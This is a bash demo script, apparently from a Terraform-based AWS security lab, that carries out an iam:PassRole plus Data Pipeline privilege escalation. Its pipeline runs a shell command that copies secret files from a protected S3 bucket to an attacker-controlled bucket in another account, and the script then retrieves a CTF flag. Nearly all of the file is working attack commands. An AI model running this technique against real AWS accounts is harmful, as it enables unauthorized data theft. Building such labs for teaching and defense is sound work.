#!/bin/bash

# Demo script for iam:PassRole + Data Pipeline data exfiltration to S3 bucket
# This script demonstrates how a user with iam:PassRole and Data Pipeline permissions
# can exfiltrate sensitive S3 data by passing a read-only role to a pipeline that runs
# arbitrary shell commands on EC2 instances. The exfil bucket is attacker-controlled
# infrastructure (deployed in the attacker account), not a victim misconfiguration.


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a command before executing it
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-datapipeline-001-to-bucket-starting-user"
PIPELINE_ROLE="pl-prod-datapipeline-001-to-bucket-pipeline-role"
PIPELINE_NAME="pl-datapipeline-001-exfil-pipeline"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}Data Pipeline Data Exfiltration Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_bucket_iam_passrole_datapipeline_pipeline.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials and bucket names from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')
SENSITIVE_BUCKET=$(echo "$MODULE_OUTPUT" | jq -r '.sensitive_bucket_name')
EXFIL_BUCKET=$(echo "$MODULE_OUTPUT" | jq -r '.exfil_bucket_name')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Extract attacker account credentials (used to read from the attacker-controlled exfil bucket)
ATTACKER_ACCESS_KEY=$(terraform output -raw attacker_admin_user_access_key_id 2>/dev/null || echo "")
ATTACKER_SECRET_KEY=$(terraform output -raw attacker_admin_user_secret_access_key 2>/dev/null || echo "")

if [ -n "$ATTACKER_ACCESS_KEY" ] && [ "$ATTACKER_ACCESS_KEY" != "null" ]; then
    echo "Attacker account credentials found -- will use attacker account to read exfil bucket"
    HAVE_ATTACKER_CREDS=true
else
    echo "No attacker account configured -- exfil bucket is in prod account (demo convenience mode)"
    echo "Falling back to starting user credentials to read the exfil bucket"
    echo "(the starting user's IAM policy includes a LabSimulationReadExfilBucket statement"
    echo " for exactly this case — see scenario.yaml lab_simulation permissions)"
    HAVE_ATTACKER_CREDS=false
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Region: $AWS_REGION"
echo "Sensitive Bucket: $SENSITIVE_BUCKET"
echo "Exfiltration Bucket: $EXFIL_BUCKET"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}
use_attacker_creds() {
    if [ "$HAVE_ATTACKER_CREDS" = "true" ]; then
        export AWS_ACCESS_KEY_ID="$ATTACKER_ACCESS_KEY"
        export AWS_SECRET_ACCESS_KEY="$ATTACKER_SECRET_KEY"
    else
        # Fallback: no separate attacker account configured. The exfil bucket lives in
        # prod and the starting user has s3:GetObject/s3:ListBucket on it via the
        # LabSimulationReadExfilBucket IAM statement.
        export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
        export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    fi
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 2: Verify starting user identity
echo -e "${YELLOW}Step 2: Verifying starting user credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 4: Verify we don't have direct bucket access
echo -e "${YELLOW}Step 4: Verifying we don't have direct access to sensitive bucket${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Attempting to read sensitive data directly (should fail)..."
show_cmd "Attacker" "aws s3 cp s3://$SENSITIVE_BUCKET/secret-data.txt -"
if aws s3 cp s3://$SENSITIVE_BUCKET/secret-data.txt - 2>/dev/null; then
    echo -e "${RED}⚠ Unexpectedly have direct bucket access already${NC}"
else
    echo -e "${GREEN}✓ Confirmed: Cannot access sensitive bucket directly (as expected)${NC}"
fi
echo ""

# Step 5: Explain the attack vector
echo -e "${YELLOW}Step 5: Understanding the attack vector${NC}"
echo "The victim misconfiguration:"
echo "  - Starting user has iam:PassRole on the pipeline role"
echo "  - Starting user has Data Pipeline permissions (CreatePipeline, PutPipelineDefinition, ActivatePipeline)"
echo "  - Pipeline role has s3:GetObject on the sensitive bucket"
echo "  - Together: an attacker can run arbitrary shell commands as the pipeline role"
echo "    and read data from the sensitive bucket that they cannot access directly."
echo ""
echo "The attacker brings their own exfil bucket in a separate account."
echo "Its resource policy grants the victim account permission to write to it."
echo ""
echo -e "${BLUE}The victim's only misconfiguration is the PassRole + Data Pipeline combination on the IAM side.${NC}"
echo ""

# [EXPLOIT] Step 6: Create Data Pipeline
echo -e "${YELLOW}Step 6: Creating Data Pipeline${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Pipeline name: $PIPELINE_NAME"

show_attack_cmd "Attacker" "aws datapipeline create-pipeline --region $AWS_REGION --name \"$PIPELINE_NAME\" --unique-id \"datapipeline-\$(date +%s)\" --query 'pipelineId' --output text"
PIPELINE_ID=$(aws datapipeline create-pipeline \
    --region $AWS_REGION \
    --name "$PIPELINE_NAME" \
    --unique-id "datapipeline-$(date +%s)" \
    --query 'pipelineId' \
    --output text)

echo "Pipeline ID: $PIPELINE_ID"
echo -e "${GREEN}✓ Successfully created Data Pipeline${NC}\n"

# Step 7: Create pipeline definition with exfiltration command
echo -e "${YELLOW}Step 7: Creating pipeline definition with exfiltration command${NC}"
echo "Creating pipeline definition that will:"
echo "  1. Launch an EC2 instance with the pipeline role"
echo "  2. Copy sensitive data from $SENSITIVE_BUCKET"
echo "  3. Write cross-account to attacker-controlled exfil bucket $EXFIL_BUCKET"
echo ""

# Create the pipeline definition JSON
PIPELINE_ROLE_ARN="arn:aws:iam::${ACCOUNT_ID}:role/${PIPELINE_ROLE}"

# Get a default resource role for the pipeline infrastructure
RESOURCE_ROLE_ARN="arn:aws:iam::${ACCOUNT_ID}:role/${PIPELINE_ROLE}"

cat > /tmp/pipeline_definition.json << EOF
{
  "objects": [
    {
      "id": "Default",
      "name": "Default",
      "scheduleType": "ONDEMAND",
      "failureAndRerunMode": "CASCADE",
      "role": "$PIPELINE_ROLE_ARN",
      "resourceRole": "$RESOURCE_ROLE_ARN"
    },
    {
      "id": "ExfilActivity",
      "name": "ExfilActivity",
      "type": "ShellCommandActivity",
      "command": "aws s3 cp s3://$SENSITIVE_BUCKET/secret-data.txt s3://$EXFIL_BUCKET/exfiltrated.txt --region $AWS_REGION && aws s3 cp s3://$SENSITIVE_BUCKET/flag.txt s3://$EXFIL_BUCKET/flag.txt --region $AWS_REGION",
      "runsOn": {
        "ref": "ExfilResource"
      }
    },
    {
      "id": "ExfilResource",
      "name": "ExfilResource",
      "type": "Ec2Resource",
      "instanceType": "t3.micro",
      "terminateAfter": "30 Minutes",
      "securityGroups": "default"
    }
  ]
}
EOF

echo -e "${GREEN}✓ Pipeline definition created${NC}\n"

# [EXPLOIT] Step 8: Put pipeline definition
echo -e "${YELLOW}Step 8: Uploading pipeline definition${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

show_attack_cmd "Attacker" "aws datapipeline put-pipeline-definition --region $AWS_REGION --pipeline-id \"$PIPELINE_ID\" --pipeline-definition file:///tmp/pipeline_definition.json --output json"
aws datapipeline put-pipeline-definition \
    --region $AWS_REGION \
    --pipeline-id "$PIPELINE_ID" \
    --pipeline-definition file:///tmp/pipeline_definition.json \
    --output json > /tmp/pipeline_put_result.json

# Check if the pipeline definition was accepted
VALIDATION_ERRORS=$(cat /tmp/pipeline_put_result.json | jq -r '.validationErrors // [] | length')

if [ "$VALIDATION_ERRORS" != "0" ]; then
    echo -e "${RED}Error: Pipeline definition has validation errors${NC}"
    cat /tmp/pipeline_put_result.json | jq '.validationErrors'
    rm -f /tmp/pipeline_definition.json /tmp/pipeline_put_result.json
    aws datapipeline delete-pipeline --region $AWS_REGION --pipeline-id "$PIPELINE_ID"
    exit 1
fi

echo -e "${GREEN}✓ Pipeline definition uploaded successfully${NC}\n"

# [EXPLOIT] Step 9: Activate pipeline
echo -e "${YELLOW}Step 9: Activating the pipeline${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "This will launch an EC2 instance and execute the exfiltration command..."

show_attack_cmd "Attacker" "aws datapipeline activate-pipeline --region $AWS_REGION --pipeline-id \"$PIPELINE_ID\" --output json"
aws datapipeline activate-pipeline \
    --region $AWS_REGION \
    --pipeline-id "$PIPELINE_ID" \
    --output json > /dev/null

echo -e "${GREEN}✓ Pipeline activated${NC}\n"

# Step 10: Wait for pipeline execution
echo -e "${YELLOW}Step 10: Waiting for pipeline to execute${NC}"
echo "The pipeline will:"
echo "  1. Launch an EC2 instance (takes ~30-45 seconds)"
echo "  2. Execute the exfiltration command"
echo "  3. Copy the sensitive data to the exfil bucket"
echo ""
echo "Waiting 60 seconds for EC2 instance launch and execution..."

# Wait with progress indicators
for i in {1..60}; do
    echo -n "."
    sleep 1
    if [ $((i % 10)) -eq 0 ]; then
        echo -n " ${i}s"
    fi
done
echo ""
echo -e "${GREEN}✓ Wait complete${NC}\n"

# [OBSERVATION] Step 11: Verify exfiltration was successful
echo -e "${YELLOW}Step 11: Verifying exfiltration was successful${NC}"
use_attacker_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Checking attacker-controlled exfil bucket for the exfiltrated file..."

# First check if the file exists
IDENTITY_LABEL="Attacker"
show_cmd "$IDENTITY_LABEL" "aws s3 ls s3://$EXFIL_BUCKET/exfiltrated.txt --region $AWS_REGION"
if aws s3 ls s3://$EXFIL_BUCKET/exfiltrated.txt --region $AWS_REGION &> /dev/null; then
    echo -e "${GREEN}✓ Exfiltrated file found in attacker-controlled bucket!${NC}"
    echo ""
else
    echo -e "${YELLOW}⚠ Exfiltrated file not yet available. The pipeline may still be executing.${NC}"
    echo "You can check the pipeline status with:"
    echo "  aws datapipeline list-runs --region $AWS_REGION --pipeline-id $PIPELINE_ID"
    echo ""
    echo -e "${YELLOW}Waiting an additional 30 seconds...${NC}"
    sleep 30
fi

# [OBSERVATION] Step 12: Read the exfiltrated data
echo -e "${YELLOW}Step 12: Reading the exfiltrated sensitive data${NC}"
use_attacker_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Retrieving the exfiltrated file from attacker-controlled bucket: s3://$EXFIL_BUCKET/exfiltrated.txt"
echo ""

show_cmd "$IDENTITY_LABEL" "aws s3 cp s3://$EXFIL_BUCKET/exfiltrated.txt - --region $AWS_REGION"
if aws s3 cp s3://$EXFIL_BUCKET/exfiltrated.txt - --region $AWS_REGION 2>/dev/null; then
    echo ""
    echo -e "${GREEN}✓ Successfully read exfiltrated sensitive data!${NC}"
    echo -e "${GREEN}✓ SENSITIVE DATA EXFILTRATED TO ATTACKER-CONTROLLED BUCKET${NC}"
else
    echo -e "${YELLOW}⚠ Could not read exfiltrated data yet${NC}"
    echo "The pipeline execution may take longer. Check back in a few minutes."
    echo ""
    echo "To manually check the exfiltration status (using attacker account credentials):"
    echo "  aws s3 ls s3://$EXFIL_BUCKET/ --region $AWS_REGION"
    echo "  aws s3 cp s3://$EXFIL_BUCKET/exfiltrated.txt - --region $AWS_REGION"
fi
echo ""

# [EXPLOIT] Step 13: Capture the CTF flag
echo -e "${YELLOW}Step 13: Capturing CTF flag from exfil bucket${NC}"
use_attacker_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Retrieving flag.txt from attacker-controlled exfil bucket..."
echo ""

show_attack_cmd "$IDENTITY_LABEL" "aws s3 cp s3://$EXFIL_BUCKET/flag.txt - --region $AWS_REGION"
FLAG_VALUE=$(aws s3 cp s3://$EXFIL_BUCKET/flag.txt - --region $AWS_REGION 2>/dev/null)

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from s3://$EXFIL_BUCKET/flag.txt${NC}"
    echo "The pipeline may still be copying flag.txt. Check back in a minute."
fi
echo ""

# Clean up temporary files
rm -f /tmp/pipeline_definition.json /tmp/pipeline_put_result.json

# Summary
# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ DATA EXFILTRATION SUCCESSFUL + CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER (with iam:PassRole and Data Pipeline permissions)"
echo "2. Created Data Pipeline with pipeline role: $PIPELINE_ROLE"
echo "3. Pipeline launched EC2 instance with the role attached"
echo "4. EC2 instance read sensitive data from: $SENSITIVE_BUCKET"
echo "   (pipeline role has s3:GetObject on the sensitive bucket via IAM)"
echo "5. EC2 instance wrote data cross-account to attacker-controlled exfil bucket: $EXFIL_BUCKET"
echo "   (attacker bucket policy grants the victim account write access)"
echo "6. Retrieved exfiltrated data from the attacker-controlled exfil bucket"
echo "7. Achieved: Sensitive data exfiltrated from a bucket the starting user cannot access directly"

echo -e "\n${BLUE}Key Security Lesson:${NC}"
echo "The victim's only misconfiguration is on the IAM side: a user with iam:PassRole"
echo "on a role that has read access to sensitive data, combined with Data Pipeline"
echo "permissions. That combination lets an attacker run arbitrary shell commands as"
echo "the pipeline role and read data they cannot access directly."
echo ""
echo "The exfil bucket is attacker-controlled infrastructure -- not a victim misconfiguration."
echo ""
echo -e "${RED}Detect and restrict iam:PassRole to specific services and specific role ARNs.${NC}"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo -e "  $STARTING_USER → (CreatePipeline + PassRole)"
echo -e "  → Data Pipeline with $PIPELINE_ROLE (s3:GetObject on sensitive bucket)"
echo -e "  → EC2 Instance → Read from $SENSITIVE_BUCKET"
echo -e "  → Write cross-account to attacker bucket $EXFIL_BUCKET"
echo -e "  → Sensitive data exfiltrated"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- Data Pipeline: $PIPELINE_ID"
echo "- Pipeline Name: $PIPELINE_NAME"
echo "- EC2 Instance: (launched by pipeline, may still be running)"
echo "- Exfiltrated File: s3://$EXFIL_BUCKET/exfiltrated.txt"

echo -e "\n${RED}⚠ Warning: The Data Pipeline and EC2 instance may still be active${NC}"
echo -e "${RED}⚠ Active pipelines and EC2 instances incur charges${NC}"
echo ""
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
